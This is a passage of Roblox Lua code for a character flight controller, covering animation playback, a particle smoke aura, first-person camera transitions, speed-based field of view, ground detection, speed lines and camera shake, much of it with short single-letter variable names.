				N.Priority = Enum.AnimationPriority.Idle
				local A = pcall(function()
					N:Play(0, 0, 1)
				end)
				RunService.Heartbeat:Wait()
				pcall(function()
					N:Stop(0)
				end)
				pcall(function()
					N:Destroy()
				end)
			end)
		end
		function FlyController.cacheSelectedAnimations()
			local C = idleAnimations[R]
			if C then
				FlyController.cacheAnimationId(C.AnimationId)
			end
			local J = F[s]
			if J then
				FlyController.cacheAnimationId(J.AnimationId)
			end
			for C = 1, 4, 1 do
				local J = W[y[C]]
				if J then
					FlyController.cacheAnimationId(J.animId)
				end
			end
		end
		function FlyController.blockDefaultAnims()
			if not animator or not animator.Parent then
				return
			end
			if os.clock() < runtime.suppressBlockDefaultAnimsUntil then
				return
			end
			for U, C in ipairs(animator:GetPlayingAnimationTracks()) do
				if C ~= g.active and (C ~= g.replicated and not runtime.fadingTracks[C]) then
					pcall(function()
						C:Stop(0)
					end)
				end
			end
		end
		function FlyController.resetFOV(U)
			(TweenService:Create(
				workspace.CurrentCamera,
				TweenInfo.new(U or 0.8, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
				{ FieldOfView = flightConfig.FOV_BASE }
				)):Play()
			flightState.currentFOV = flightConfig.FOV_BASE
		end
		local Jg = nil
		local Eg = nil
		function runtime.ensureReplicatedIdleAnimInstance(U)
			if runtime.replicatedIdleAnimInstance and runtime.replicatedIdleAnimInstance.Parent == U then
				return runtime.replicatedIdleAnimInstance
			end
			local C = U:FindFirstChild("ReplicatedIdle")
			if not C then
				C = Instance.new("Animation")
				C.Name = "ReplicatedIdle"
				C.Parent = U
			end
			runtime.replicatedIdleAnimInstance = C
			return C
		end
		function FlyController.cleanupIdlePlayback()
			if Jg then
				pcall(function()
					Jg:Disconnect()
				end)
				Jg = nil
			end
			if Eg then
				pcall(function()
					Eg:Disconnect()
				end)
				Eg = nil
			end
			if g.active then
				FlyController.fadeOutAndDestroy(g.active, Cg)
				g.active = nil
			end
			if g.replicated then
				FlyController.fadeOutAndDestroy(g.replicated, Cg)
				g.replicated = nil
			end
		end
		function FlyController.hardResetIdlePlayback()
			if Jg then
				pcall(function()
					Jg:Disconnect()
				end)
				Jg = nil
			end
			if Eg then
				pcall(function()
					Eg:Disconnect()
				end)
				Eg = nil
			end
			if g.active then
				FlyController.fadeOutAndDestroy(g.active, Cg)
				g.active = nil
			end
			if g.replicated then
				pcall(function()
					g.replicated:Stop(0)
				end)
				pcall(function()
					g.replicated:Destroy()
				end)
				g.replicated = nil
			end
		end
		function FlyController.playCurrentIdle(C)
			if not humanoid or not humanoid.Parent then
				return
			end
			FlyController.cleanupIdlePlayback()
			runtime.replicatedIdleSwitchGeneration = runtime.replicatedIdleSwitchGeneration + 1
			local E = runtime.replicatedIdleSwitchGeneration
			local N = idleAnimations[R]
			if not N then
				return
			end
			local A = R
			local o = Instance.new("Animation")
			o.AnimationId = N.AnimationId
			local t, L = pcall(function()
				return animator:LoadAnimation(o)
			end)
			if not t or not L then
				return
			end
			g.active = L
			L.Looped = false
			pcall(function()
				L:Play(C or Cg, 1, N.PlaybackSpeed)
				L.TimePosition = N.Start
			end)
			if D[A] then
				local U = humanoid.Parent
				if U then
					local C = runtime.ensureReplicatedIdleAnimInstance(U)
					C.AnimationId = N.AnimationId
					task.spawn(function()
						task.wait(0.15)
						if runtime.replicatedIdleSwitchGeneration ~= E then
							return
						end
						if not U or not U.Parent then
							return
						end
						if C.AnimationId ~= N.AnimationId then
							return
						end
						local A = animator:LoadAnimation(C)
						if runtime.replicatedIdleSwitchGeneration ~= E then
							pcall(function()
								A:Destroy()
							end)
							return
						end
						g.replicated = A
						A.Looped = true
						A:Play(0.05, 1, N.PlaybackSpeed)
						pcall(function()
							A.TimePosition = N.Start
						end)
						for U, C in ipairs({ 0.3, 0.8 }) do
							task.spawn(function()
								task.wait(C)
								if runtime.replicatedIdleSwitchGeneration ~= E then
									return
								end
								if g.replicated ~= A then
									return
								end
								pcall(function()
									A:AdjustWeight(1, 0.05)
								end)
							end)
						end
						local o, t = N.Start, N.End
						local L = true
						Eg = RunService.Heartbeat:Connect(function(U)
							if g.replicated ~= A then
								if Eg then
									Eg:Disconnect()
									Eg = nil
								end
								return
							end
							local C, J = pcall(function()
								return A.TimePosition
							end)
							if not C or not J then
								return
							end
							if L and J >= t then
								pcall(function()
									A.TimePosition = t
									A:AdjustSpeed(0)
									L = false
								end)
							elseif not L then
								local C = J - (U * N.PlaybackSpeed)
								if C <= o then
									pcall(function()
										A.TimePosition = o
										A:AdjustSpeed(N.PlaybackSpeed)
										L = true
									end)
								else
									pcall(function()
										A.TimePosition = C
									end)
								end
							end
						end)
					end)
				end
			end
			local X = true
			local H = (A == "BasicIdle")
			local O = N.PlaybackSpeed
			Jg = RunService.Heartbeat:Connect(function(C)
				if not flightState.flying or not g.active or g.active ~= L then
					if Jg then
						Jg:Disconnect()
						Jg = nil
					end
					return
				end
				if not humanoid or not humanoid.Parent then
					FlyController.cleanupIdlePlayback()
					return
				end
				local J, E = pcall(function()
					return L.TimePosition
				end)
				if not J or not E then
					FlyController.cleanupIdlePlayback()
					return
				end
				local A, o = N.Start, N.End
				if H then
					if X and E >= o then
						pcall(function()
							L.TimePosition = A
							L:AdjustSpeed(O)
							if not L.IsPlaying then
								L:Play(Cg, 1, O)
							end
							X = true
						end)
					elseif not X and E <= A then
						pcall(function()
							L.TimePosition = A
							L:AdjustSpeed(O)
							X = true
						end)
					end
					pcall(function()
						L:AdjustSpeed(O)
					end)
				else
					if X and E >= o then
						pcall(function()
							L.TimePosition = o
							L:AdjustSpeed(0)
							X = false
						end)
					elseif not X then
						local U = E - (C * N.PlaybackSpeed)
						if U <= A then
							pcall(function()
								L.TimePosition = A
								L:AdjustSpeed(N.PlaybackSpeed)
								X = true
							end)
						else
							pcall(function()
								L.TimePosition = U
							end)
						end
					end
				end
				if not L.IsPlaying then
					pcall(function()
						L:Play(Cg, 1, H and O or (X and N.PlaybackSpeed or 0))
					end)
				end
			end)
		end
		function FlyController.playBoostLevelAnim(C)
			if not humanoid or not humanoid.Parent then
				return
			end
			FlyController.cleanupIdlePlayback()
			local J = w[C]
			if not J then
				return
			end
			local E = Instance.new("Animation")
			E.AnimationId = J.AnimationId
			local N, A = pcall(function()
				return animator:LoadAnimation(E)
			end)
			if not N or not A then
				return
			end
			g.active = A
			A.Looped = true
			A.Priority = Enum.AnimationPriority.Action4
			pcall(function()
				A:Play(Cg, 1, J.PlaybackSpeed)
			end)
		end
		local gear5AuraAttachments = {}
		function FlyController.stopGear5Aura()
			for index = #gear5AuraAttachments, 1, -1 do
				local attachment = gear5AuraAttachments[index]
				pcall(function()
					attachment:Destroy()
				end)
				gear5AuraAttachments[index] = nil
			end
		end
		function FlyController.updateGear5Aura()
			local luffyPoseSelected = R == "LuffyGear5"
			if runtime.killed or not flightState.flying or not flightState.vfxEnabled or not luffyPoseSelected then
				FlyController.stopGear5Aura()
				return
			end
			for _, attachment in ipairs(gear5AuraAttachments) do
				if attachment.Parent then
					return
				end
			end
			FlyController.stopGear5Aura()

			local upperTorso = character:FindFirstChild("UpperTorso") or rootPart
			local lowerTorso = character:FindFirstChild("LowerTorso") or rootPart
			local function addAuraEmitter(part, name, position, rate, size, transparency, speed, lifetime, color)
				local attachment = Instance.new("Attachment")
				attachment.Name = name .. "Attachment"
				attachment.Position = position
				attachment.Parent = part
				table.insert(gear5AuraAttachments, attachment)

				local emitter = Instance.new("ParticleEmitter")
				emitter.Name = name
				emitter.Texture = "rbxasset://textures/particles/smoke_main.dds"
				emitter.Color = color
				emitter.LightEmission = 0.08
				emitter.LightInfluence = 0.65
				emitter.Orientation = Enum.ParticleOrientation.FacingCamera
				emitter.EmissionDirection = Enum.NormalId.Top
				emitter.SpreadAngle = Vector2.new(180, 180)
				emitter.Size = size
				emitter.Transparency = transparency
				emitter.Speed = speed
				emitter.Lifetime = lifetime
				emitter.Rate = rate
				emitter.Drag = 1.2
				emitter.Acceleration = Vector3.new(0, 1.2, 0)
				emitter.RotSpeed = NumberRange.new(-28, 28)
				emitter.Rotation = NumberRange.new(0, 360)
				emitter.LockedToPart = true
				emitter.Parent = attachment
			end

			addAuraEmitter(
				lowerTorso,
				"IFlyGear5Smoke",
				Vector3.new(0, 0, 0),
				5,
				NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.9),
					NumberSequenceKeypoint.new(0.45, 2),
					NumberSequenceKeypoint.new(1, 3.2),
				}),
				NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.58),
					NumberSequenceKeypoint.new(0.5, 0.78),
					NumberSequenceKeypoint.new(1, 1),
				}),
				NumberRange.new(0.7, 1.4),
				NumberRange.new(1.2, 1.8),
				ColorSequence.new(Color3.fromRGB(205, 210, 220), Color3.fromRGB(245, 245, 250))
			)
			addAuraEmitter(
				upperTorso,
				"IFlyGear5WhiteMist",
				Vector3.new(0, 0.1, 0),
				5,
				NumberSequence.new({
					NumberSequenceKeypoint.new(0, 1),
					NumberSequenceKeypoint.new(0.5, 2.3),
					NumberSequenceKeypoint.new(1, 3.6),
				}),
				NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.72),
					NumberSequenceKeypoint.new(0.45, 0.82),
					NumberSequenceKeypoint.new(1, 1),
				}),
				NumberRange.new(0.2, 0.65),
				NumberRange.new(1.2, 1.7),
				ColorSequence.new(Color3.fromRGB(245, 248, 255), Color3.fromRGB(255, 255, 255))
			)
			local head = character:FindFirstChild("Head")
			if head then
				addAuraEmitter(
					head,
					"IFlyGear5HeadMist",
					Vector3.new(0, 0.45, 0),
					2,
					NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.7),
						NumberSequenceKeypoint.new(0.5, 1.7),
						NumberSequenceKeypoint.new(1, 2.6),
					}),
					NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.82),
						NumberSequenceKeypoint.new(0.5, 0.84),
						NumberSequenceKeypoint.new(1, 1),
					}),
					NumberRange.new(0.2, 0.55),
					NumberRange.new(1.1, 1.5),
					ColorSequence.new(Color3.fromRGB(248, 250, 255), Color3.fromRGB(255, 255, 255))
				)
			end
			-- Small puffs around the torso keep the smoke from becoming one solid cloud.
			for _, offset in ipairs({
				Vector3.new(1.25, 0.15, 0),
				Vector3.new(-1.25, 0.15, 0),
				Vector3.new(0, 0.15, 1.05),
				Vector3.new(0, 0.15, -1.05),
				}) do
				addAuraEmitter(
					upperTorso,
					"IFlyGear5AuraPuff",
					offset,
					0.8,
					NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.8),
						NumberSequenceKeypoint.new(0.45, 1.7),
						NumberSequenceKeypoint.new(1, 2.7),
					}),
					NumberSequence.new({
						NumberSequenceKeypoint.new(0, 0.65),
						NumberSequenceKeypoint.new(0.5, 0.82),
						NumberSequenceKeypoint.new(1, 1),
					}),
					NumberRange.new(0.2, 0.55),
					NumberRange.new(1.1, 1.6),
					ColorSequence.new(Color3.fromRGB(230, 235, 245), Color3.fromRGB(255, 255, 255))
				)
			end
		end
		function FlyController.getHead()
			return character and character:FindFirstChild(flightConfig.HEAD_PART_NAME)
		end
		function FlyController.hideCharacterParts()
			firstPersonState.hidden = {}
			local U = localPlayer.Character
			if not U then
				return
			end
			local C = {}
			local function J(U)
				C[U] = true
			end
			local E = U:FindFirstChild(flightConfig.HEAD_PART_NAME)
			if E then
				J(E)
				for U, C in ipairs(E:GetDescendants()) do
					if C:IsA("BasePart") or C:IsA("Decal") or C:IsA("Texture") then
						J(C)
					end
				end
			end
			for U, C in ipairs(U:GetDescendants()) do
				if C:IsA("Accessory") then
					local U = C:FindFirstChild("Handle")
					if U and U:IsA("BasePart") then
						local C = E and E.Position.Y or 0
						local N = math.abs(U.Position.Y - C) < 2
						if N then
							J(U)
							for U, C in ipairs(U:GetDescendants()) do
								if C:IsA("Decal") or C:IsA("Texture") then
									J(C)
								end
							end
						end
					end
				end
			end
			for U in pairs(C) do
				local C = U.LocalTransparencyModifier
				firstPersonState.hidden[#firstPersonState.hidden + 1] = { obj = U, val = C, target = 1 }
				pcall(function()
					U.LocalTransparencyModifier = 1
				end)
			end
			for U, J in ipairs(U:GetDescendants()) do
				if J:IsA("BasePart") and not C[J] then
					firstPersonState.hidden[#firstPersonState.hidden + 1] =
						{ obj = J, val = J.LocalTransparencyModifier, target = 0 }
					pcall(function()
						J.LocalTransparencyModifier = 0
					end)
				end
			end
		end
		function FlyController.restoreCharacterParts()
			for U, C in ipairs(firstPersonState.hidden) do
				pcall(function()
					C.obj.LocalTransparencyModifier = C.val
				end)
			end
			firstPersonState.hidden = {}
		end
		function FlyController.enterFirstPerson()
			if flightState.isFirstPerson then
				return
			end
			if not flightState.flying and not flightState.takingOff then
				return
			end
			local C = FlyController.getHead()
			if not C then
				return
			end
			flightState.isFirstPerson = true
			local N = workspace.CurrentCamera.CFrame
			local A = N.LookVector
			flightState.fpYaw = math.atan2(-A.X, -A.Z)
			flightState.fpPitch = math.asin(math.clamp(A.Y, -1, 1))
			local o = workspace.CurrentCamera
			firstPersonState.savedCameraType = o.CameraType
			firstPersonState.savedCameraSubject = o.CameraSubject
			firstPersonState.savedFOV = o.FieldOfView
			firstPersonState.savedCameraDistance = ((o.CFrame.Position - C.Position)).Magnitude
			local t = o.CFrame
			local L = 0
			local X = 0.45
			local H = 2.5
			local e = false
			runtime.fpCameraGen = runtime.fpCameraGen + 1
			local O = runtime.fpCameraGen
			o.CameraType = Enum.CameraType.Scriptable
			firstPersonState.mouseConn = UserInputService.InputChanged:Connect(function(U)
				if not flightState.isFirstPerson then
					return
				end
				if U.UserInputType == Enum.UserInputType.MouseMovement then
					flightState.fpYaw = flightState.fpYaw - U.Delta.X * flightConfig.FP_SENSITIVITY
					flightState.fpPitch = math.clamp(
						flightState.fpPitch - U.Delta.Y * flightConfig.FP_SENSITIVITY,
						math.rad(-80),
						math.rad(80)
					)
				end
			end)
			firstPersonState.conn = RunService.RenderStepped:Connect(function(C)
				if runtime.killed then
					return
				end
				if not flightState.isFirstPerson then
					return
				end
				if runtime.fpCameraGen ~= O then
					if firstPersonState.conn then
						firstPersonState.conn:Disconnect()
						firstPersonState.conn = nil
					end
					return
				end
				local J = FlyController.getHead()
				if not J then
					return
				end
				local subaruBeatOffset = 0
				if FlyController.isSubaruBoostActive() and runtime.subaruBeatStartedAt then
					local beatPhase = ((os.clock() - runtime.subaruBeatStartedAt) % 0.4) / 0.4
					local beatZoom = (1 - math.cos(beatPhase * math.pi * 2)) * 0.5
					subaruBeatOffset = -0.18 * beatZoom
				end
				local N = (
					(
						(CFrame.new(J.CFrame.Position) * CFrame.Angles(0, flightState.fpYaw, 0))
							* CFrame.Angles(flightState.fpPitch, 0, 0)
					) * CFrame.new(flightState.fpShakeOffsetX, flightState.fpShakeOffsetY, subaruBeatOffset)
				)
					* CFrame.Angles(flightState.fpShakePitch, flightState.fpShakeYaw, flightState.fpShakeRoll)
				if L < X then
					L = L + C
					local E = math.clamp(L / X, 0, 1)
					E = 1 - (1 - E) ^ 3
					local A = t:Lerp(N, E)
					workspace.CurrentCamera.CFrame = A
					if not e and ((A.Position - J.CFrame.Position)).Magnitude < H then
						e = true
						FlyController.hideCharacterParts()
					end
				else
					workspace.CurrentCamera.CFrame = N
					if not e then
						e = true
						FlyController.hideCharacterParts()
					end
				end
			end)
			firstPersonState.enforceConn = RunService.Heartbeat:Connect(function()
				if runtime.killed then
					return
				end
				if not flightState.isFirstPerson then
					return
				end
				if runtime.fpCameraGen ~= O then
					if firstPersonState.enforceConn then
						firstPersonState.enforceConn:Disconnect()
						firstPersonState.enforceConn = nil
					end
					return
				end
				for U, C in ipairs(firstPersonState.hidden) do
					pcall(function()
						if C.obj.LocalTransparencyModifier ~= C.target then
							C.obj.LocalTransparencyModifier = C.target
						end
					end)
				end
			end)
		end
		function FlyController.tweenOutOfFirstPerson(C)
			local E = workspace.CurrentCamera
			local N = E.CFrame
			local A = N.LookVector
			local o = firstPersonState.savedCameraDistance or 12
			runtime.fpTweeningOut = true
			runtime.fpCameraGen = runtime.fpCameraGen + 1
			local t = runtime.fpCameraGen
			local L = 0
			local X = 0.3
			local e
			e = RunService.RenderStepped:Connect(function(J)
				if runtime.fpCameraGen ~= t then
					if e then
						e:Disconnect()
						e = nil
					end
					runtime.fpTweeningOut = false
					return
				end
				L = L + J
				local E = math.clamp(L / X, 0, 1)
				E = 1 - (1 - E) ^ 2
				local O = FlyController.getHead()
				local P = pcall(function()
					local U = N
					if O then
						local C = O.Position
						local J = (C - A * o) + Vector3.new(0, 2, 0)
						local E = J - C
						local N = RaycastParams.new()
						N.FilterDescendantsInstances = { character }
						N.FilterType = Enum.RaycastFilterType.Exclude
						local t = workspace:Raycast(C, E, N)
						if t then
							local U = math.max(((t.Position - C)).Magnitude - 0.5, 1)
							J = (C - A * U) + Vector3.new(0, 2, 0)
						end
						U = CFrame.new(J, C)
					end
					workspace.CurrentCamera.CFrame = N:Lerp(U, E)
				end)
				if not P or E >= 1 then
					if e then
						e:Disconnect()
						e = nil
					end
					runtime.fpTweeningOut = false
					if C then
						pcall(C)
					end
				end
			end)
		end
		function FlyController.exitFirstPerson()
			if not flightState.isFirstPerson then
				return
			end
			flightState.isFirstPerson = false
			flightState.fpShakePitch = 0
			flightState.fpShakeYaw = 0
			flightState.fpShakeRoll = 0
			flightState.fpShakeOffsetX = 0
			flightState.fpShakeOffsetY = 0
			if firstPersonState.mouseConn then
				firstPersonState.mouseConn:Disconnect()
				firstPersonState.mouseConn = nil
			end
			if firstPersonState.conn then
				firstPersonState.conn:Disconnect()
				firstPersonState.conn = nil
			end
			if firstPersonState.enforceConn then
				firstPersonState.enforceConn:Disconnect()
				firstPersonState.enforceConn = nil
			end
			FlyController.restoreCharacterParts()
			FlyController.tweenOutOfFirstPerson(function()
				local U = workspace.CurrentCamera
				pcall(function()
					U.CameraType = firstPersonState.savedCameraType or Enum.CameraType.Custom
					U.CameraSubject = firstPersonState.savedCameraSubject or humanoid
				end)
			end)
		end
		function FlyController.targetFOVForSpeed(U)
			if U < 10 then
				return flightConfig.FOV_BASE
			elseif U < 40 then
				return flightConfig.FOV_BASE
					+ (flightConfig.FOV_WALKING - flightConfig.FOV_BASE) * ((U - 10) / 30)
			elseif U < 90 then
				return flightConfig.FOV_WALKING
					+ (flightConfig.FOV_CRUISE - flightConfig.FOV_WALKING) * ((U - 40) / 50)
			elseif U < 170 then
				return flightConfig.FOV_CRUISE
					+ (flightConfig.FOV_BOOST1 - flightConfig.FOV_CRUISE) * ((U - 90) / 80)
			elseif U < 300 then
				return flightConfig.FOV_BOOST1
					+ (flightConfig.FOV_BOOST2 - flightConfig.FOV_BOOST1) * ((U - 170) / 130)
			elseif U < 490 then
				return flightConfig.FOV_BOOST2
					+ (flightConfig.FOV_BOOST3 - flightConfig.FOV_BOOST2) * ((U - 300) / 190)
			else
				return flightConfig.FOV_BOOST3
					+ (flightConfig.FOV_BOOST4 - flightConfig.FOV_BOOST3) * math.clamp((U - 490) / 110, 0, 1)
			end
		end
		function FlyController.updateFOV(C)
			if not b or not b.Parent then
				return
			end
			local J = FlyController.targetFOVForSpeed(b.Velocity.Magnitude)
			if FlyController.isSubaruBoostActive() and runtime.subaruBeatStartedAt then
				local beatPhase = ((os.clock() - runtime.subaruBeatStartedAt) % 0.4) / 0.4
				local beatZoom = (1 - math.cos(beatPhase * math.pi * 2)) * 0.5
				J = J - beatZoom * 4
			end
			flightState.currentFOV = flightState.currentFOV
				+ (J - flightState.currentFOV) * math.min(flightConfig.FOV_LERP_SPEED * C, 1)
			workspace.CurrentCamera.FieldOfView = flightState.currentFOV
		end
		local Ng = { "LeftFoot", "RightFoot" }
		function runtime.getPartLowestWorldPoint(U)
			local C = U.CFrame
			local J = U.Size * 0.5
			local E, N = math.huge, nil
			for U, A in ipairs({ -1, 1 }) do
				for U, o in ipairs({ -1, 1 }) do
					for U, t in ipairs({ -1, 1 }) do
						local L = C * Vector3.new(A * J.X, o * J.Y, t * J.Z)
						if L.Y < E then
							E = L.Y
							N = L
						end
					end
				end
			end
			return E, N
		end
		function FlyController.getLowestPointOf(U)
			local C = localPlayer.Character
			if not C then
				return nil, nil
			end
			local J, E = nil, nil
			for U, N in ipairs(U) do
				local A = C:FindFirstChild(N)
				if A and A:IsA("BasePart") then
					local U, C = runtime.getPartLowestWorldPoint(A)
					if not J or U < J then
						J = U
						E = C
					end
				end
			end
			return J, E
		end
		runtime.FOOT_POINT_MAX_HORIZ_DIST = 2.5
		function FlyController.getFootY(C)
			local J, E
			if R == "UpsideDown" and not C then
				J, E = FlyController.getLowestPointOf({ "Head" })
			end
			if not J then
				J, E = FlyController.getLowestPointOf(Ng)
			end
			if not J then
				J = rootPart.Position.Y - 3
				E = Vector3.new(rootPart.Position.X, J, rootPart.Position.Z)
			end
			if E and (rootPart and rootPart.Parent) then
				local U = rootPart.Position
				local C, J = E.X - U.X, E.Z - U.Z
				local N = math.sqrt(C * C + J * J)
				if N > runtime.FOOT_POINT_MAX_HORIZ_DIST then
					local A = runtime.FOOT_POINT_MAX_HORIZ_DIST / N
					E = Vector3.new(U.X + C * A, E.Y, U.Z + J * A)
				end
			end
			return J, E
		end
		function runtime.ensureFootTracker()
			if runtime.footTrackerPart and runtime.footTrackerPart.Parent then
				return runtime.footTrackerPart
			end
			local U = Instance.new("Part")
			U.Name = "IFlyFootTracker"
			U.Anchored = true
			U.CanCollide = false
			U.CanQuery = false
			U.CanTouch = false
			U.CastShadow = false
			U.Transparency = 1
			U.Size = Vector3.new(3.5, 1.2, 3)
			U.Parent = workspace
			runtime.footTrackerPart = U
			return U
		end
		function runtime.startFootTracker()
			runtime.ensureFootTracker()
			if runtime.footTrackerConn then
				return
			end
			runtime.footTrackerConn = RunService.Heartbeat:Connect(function()
				if runtime.killed then
					if runtime.footTrackerConn then
						runtime.footTrackerConn:Disconnect()
						runtime.footTrackerConn = nil
					end
					return
				end
				if not runtime.footTrackerPart or not runtime.footTrackerPart.Parent then
					return
				end
				local C, J = FlyController.getFootY()
				if J then
					runtime.footTrackerPart.CFrame = CFrame.new(J.X, J.Y, J.Z)
				end
			end)
		end
		function runtime.stopFootTracker()
			if runtime.footTrackerConn then
				runtime.footTrackerConn:Disconnect()
				runtime.footTrackerConn = nil
			end
		end
		function FlyController.findGroundY(C, J)
			local E = RaycastParams.new()
			E.FilterDescendantsInstances = { character }
			E.FilterType = Enum.RaycastFilterType.Exclude
			E.RespectCanCollide = true
			local N, A = FlyController.getFootY(C)
			N = N or rootPart.Position.Y
			local o = A and A.X or rootPart.Position.X
			local t = A and A.Z or rootPart.Position.Z
			local L = N + 0.5
			if J and J > L then
				L = J
			end
			local X = Vector3.new(o, L, t)
			local l = workspace:Raycast(X, Vector3.new(0, -flightConfig.LAND_SCAN_RANGE, 0), E)
			return l and l.Position.Y or nil
		end
		function FlyController.createPhysics()
			b = Instance.new("BodyVelocity")
			b.Name = "IFlyVel"
			b.MaxForce = Vector3.new(9000000000, 9000000000, 9000000000)
			b.Velocity = Vector3.zero
			b.Parent = rootPart
			I = Instance.new("BodyGyro")
			I.Name = "IFlyGyro"
			I.MaxTorque = Vector3.new(9000000000, 9000000000, 9000000000)
			I.P = 12000
			I.D = 600
			I.CFrame = rootPart.CFrame
			I.Parent = rootPart
		end
		function FlyController.destroyPhysics()
			if b and b.Parent then
				b:Destroy()
			end
			if I and I.Parent then
				I:Destroy()
			end
			b, I = nil, nil
		end
		local Ag = {
			Enum.HumanoidStateType.Jumping,
			Enum.HumanoidStateType.Climbing,
			Enum.HumanoidStateType.GettingUp,
			Enum.HumanoidStateType.Running,
			Enum.HumanoidStateType.RunningNoPhysics,
			Enum.HumanoidStateType.Seated,
			Enum.HumanoidStateType.Swimming,
		}
		function FlyController.blockHumanoidStates()
			if not humanoid or not humanoid.Parent then
				return
			end
			for U, C in ipairs(Ag) do
				pcall(function()
					humanoid:SetStateEnabled(C, false)
				end)
			end
			pcall(function()
				humanoid.Sit = false
			end)
		end
		function FlyController.restoreHumanoidStates()
			if not humanoid or not humanoid.Parent then
				return
			end
			for U, C in ipairs(Ag) do
				pcall(function()
					humanoid:SetStateEnabled(C, true)
				end)
			end
		end
		function FlyController.zeroVelocity()
			rootPart.AssemblyLinearVelocity = Vector3.zero
			rootPart.AssemblyAngularVelocity = Vector3.zero
		end
		local og = { emitter = nil, part = nil, conn = nil }
		function FlyController.createSpeedLines()
			og.part = Instance.new("Part")
			og.part.Name = "IFlySpeedLines"
			og.part.Anchored = true
			og.part.CanCollide = false
			og.part.CanTouch = false
			og.part.CanQuery = false
			og.part.CastShadow = false
			og.part.Transparency = 1
			og.part.Size = Vector3.new(1, 1, 1)
			og.part.Parent = workspace
			og.emitter = Instance.new("ParticleEmitter")
			og.emitter.Texture = "rbxassetid://2597342345"
			og.emitter.Orientation = Enum.ParticleOrientation.VelocityParallel
			og.emitter.EmissionDirection = Enum.NormalId.Front
			og.emitter.SpreadAngle = Vector2.new(90, 90)
			og.emitter.Rate = 0
			og.emitter.Lifetime = NumberRange.new(0.25, 0.45)
			og.emitter.Speed = NumberRange.new(100, 180)
			og.emitter.LightEmission = 1
			og.emitter.LightInfluence = 0
			og.emitter.Size = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0),
				NumberSequenceKeypoint.new(0.1, 0.85),
				NumberSequenceKeypoint.new(0.9, 0.85),
				NumberSequenceKeypoint.new(1, 0),
			})
			og.emitter.Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.1, 0),
				NumberSequenceKeypoint.new(0.9, 0),
				NumberSequenceKeypoint.new(1, 1),
			})
			og.emitter.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
			})
			og.emitter.RotSpeed = NumberRange.new(0, 0)
			og.emitter.Parent = og.part
		end
		function FlyController.speedLinesToIntensity(U)
			if U < 60 then
				return 0
			end
			if U < 120 then
				return ((U - 60) / 60) * 0.35
			end
			if U < 220 then
				return 0.35 + ((U - 120) / 100) * 0.3
			end
			if U < 380 then
				return 0.65 + ((U - 220) / 160) * 0.25
			end
			if U < 600 then
				return 0.9 + ((U - 380) / 220) * 0.1
			end
			local C = (flightConfig.BOOST_SPEEDS[4] or 600) * 3
			if C <= 600 then
				return 1
			end
			local J = math.clamp((U - 600) / (C - 600), 0, 1)
			return 1 + J * 0.6
		end
		function FlyController.startSpeedLinesLoop()
			if not flightState.vfxEnabled then
				return
			end
			if not og.part then
				FlyController.createSpeedLines()
			end
			local C = -1
			og.conn = RunService.RenderStepped:Connect(function()
				if
					not flightState.flying
					or not rootPart
					or not rootPart.Parent
					or not og.part
					or not og.part.Parent
				then
					if og.emitter and C ~= 0 then
						og.emitter.Rate = 0
						C = 0
					end
					return
				end
				local J = (b and b.Parent) and b.Velocity.Magnitude or 0
				local E = FlyController.speedLinesToIntensity(J)
				local N = math.floor(E * 280)
				local A = workspace.CurrentCamera
				local o = A.CFrame.LookVector
				local t = flightConfig.BOOST_SPEEDS[4] or 600
				local L = 1 + J / 1200
				local X = 15 + J * 0.08
				if J > t then
					local U = J - t
					L = L + U / 400
					X = X + U * 0.25
				end
				local l, H = 100 * L, 180 * L
				og.emitter.Speed = NumberRange.new(l, H)
				local e = (H * 0.45) * 0.75
				X = math.min(X, e)
				local P = A.CFrame.Position + o * X
				og.part.CFrame = CFrame.lookAt(P, A.CFrame.Position)
				if N ~= C then
					og.emitter.Rate = N
					C = N
				end
			end)
		end
		function FlyController.stopSpeedLines()
			if og.conn then
				og.conn:Disconnect()
				og.conn = nil
			end
			if og.emitter then
				og.emitter.Rate = 0
			end
			if og.part and og.part.Parent then
				og.part:Destroy()
				og.part = nil
				og.emitter = nil
			end
		end
		local cameraShakeState = { trauma = 0, shakeUntil = 0, conn = nil, seed = math.random(1000, 9999) }
		function FlyController.noiseVal(U, C, J)
			return (math.sin(U * C + J) * 0.5 + math.sin((U * C) * 2.1 + J * 1.3) * 0.3)
				+ math.sin((U * C) * 3.7 + J * 2.7) * 0.2
		end
		local Lg = { 0.35, 0.55, 0.85, 1 }
		function FlyController.triggerBoostShake(U)
			local C = Lg[U] * flightState.boostShakeIntensity
			cameraShakeState.trauma = math.min(cameraShakeState.trauma + C, 1)
			flightState.fpShakeTrauma = math.min(flightState.fpShakeTrauma + C, 1)
		end
		function FlyController.startShakeLoop()
			if cameraShakeState.conn then
				return
			end
			cameraShakeState.conn = RunService.RenderStepped:Connect(function(C)
				if runtime.killed then
					return
				end
				if not flightState.flying and os.clock() > cameraShakeState.shakeUntil then
					return
				end
				if flightState.isFirstPerson then
					return
				end
				if runtime.fpTweeningOut then
					return
				end
				local J = workspace.CurrentCamera
				local E = os.clock()
				local N = (b and b.Parent) and b.Velocity.Magnitude or 0
				local A = math.clamp((N - 50) / 420, 0, 1)
				local o = ((A * A) * 0.006) * flightState.boostShakeIntensity
				cameraShakeState.trauma =
					math.max(0, cameraShakeState.trauma - C * (2.5 + cameraShakeState.trauma * 3))
				local t = (cameraShakeState.trauma * cameraShakeState.trauma) * 0.05
				local L = o * FlyController.noiseVal(E, 18, cameraShakeState.seed)
					+ t * FlyController.noiseVal(E, 22, cameraShakeState.seed + 100)
				local X = o * FlyController.noiseVal(E, 15, cameraShakeState.seed + 50)
					+ t * FlyController.noiseVal(E, 25, cameraShakeState.seed + 200)
				local H = (o * 0.4) * FlyController.noiseVal(E, 12, cameraShakeState.seed + 75)
					+ (t * 0.5) * FlyController.noiseVal(E, 20, cameraShakeState.seed + 300)
